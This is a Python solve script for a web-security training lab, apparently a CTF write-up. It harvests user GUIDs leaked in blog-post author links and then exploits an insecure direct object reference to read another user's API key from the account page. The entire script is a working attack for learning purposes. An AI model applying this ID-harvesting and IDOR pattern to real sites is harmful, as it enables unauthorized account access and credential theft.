#!/usr/bin/env python3
"""Automated solve: hunt every blog author's GUID, pick carlos, read his API key.

Reusable pattern: scrape an id out of listing/detail pages, then use it in an IDOR.
Here the account page hides behind a random GUID, but each blog post leaks its author's
GUID in  <span id=blog-author><a href='/blogs?userId=GUID'>NAME</a></span>.

Run:  python3 solve.py https://<lab-id>.web-security-academy.net
"""
import sys, re, http.cookiejar, urllib.request
from urllib.parse import urlsplit

sys.path.insert(0, "/Users/napatcholthaipanich/Dev/ctf-writeups/tools/webkit")
from web_probe import do  # noqa: E402  do(opener, method, url, headers, data)

LAB = (sys.argv[1] if len(sys.argv) > 1 else "").rstrip("/")
assert LAB.startswith("http"), "pass the lab URL, e.g. python3 solve.py https://ID.web-security-academy.net"

jar = http.cookiejar.CookieJar()
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))


def get(path):
    return do(op, "GET", f"{LAB}{path}", {}, None)[2].decode("utf-8", "replace")


# 1. log in (needed to read /my-account)
csrf = re.search(r'name="csrf"\s+value="([^"]+)"', get("/login")).group(1)
do(op, "POST", f"{LAB}/login",
   {"Content-Type": "application/x-www-form-urlencoded"},
   f"csrf={csrf}&username=wiener&password=peter")

# 2. hunt: every post page leaks its author's GUID -> build name -> GUID
home = get("/")
post_ids = sorted(set(re.findall(r"/post\?postId=(\d+)", home)), key=int)
authors = {}
for pid in post_ids:
    m = re.search(r"id=blog-author><a href='/blogs\?userId=([0-9a-f-]+)'>([^<]+)</a>", get(f"/post?postId={pid}"))
    if m:
        authors[m.group(2)] = m.group(1)
print("authors found:", authors)

guid = authors.get("carlos")
assert guid, "carlos not found among blog authors"
print("carlos GUID:", guid)

# 3. IDOR: read carlos's account with his GUID, pull the API key
acct = get(f"/my-account?id={guid}")
m = re.search(r"API Key is:\s*([0-9A-Za-z]+)", acct)
print("carlos API key:", m.group(1) if m else "(not matched — grep the page yourself)")
if not m:
    print(acct[:1200])
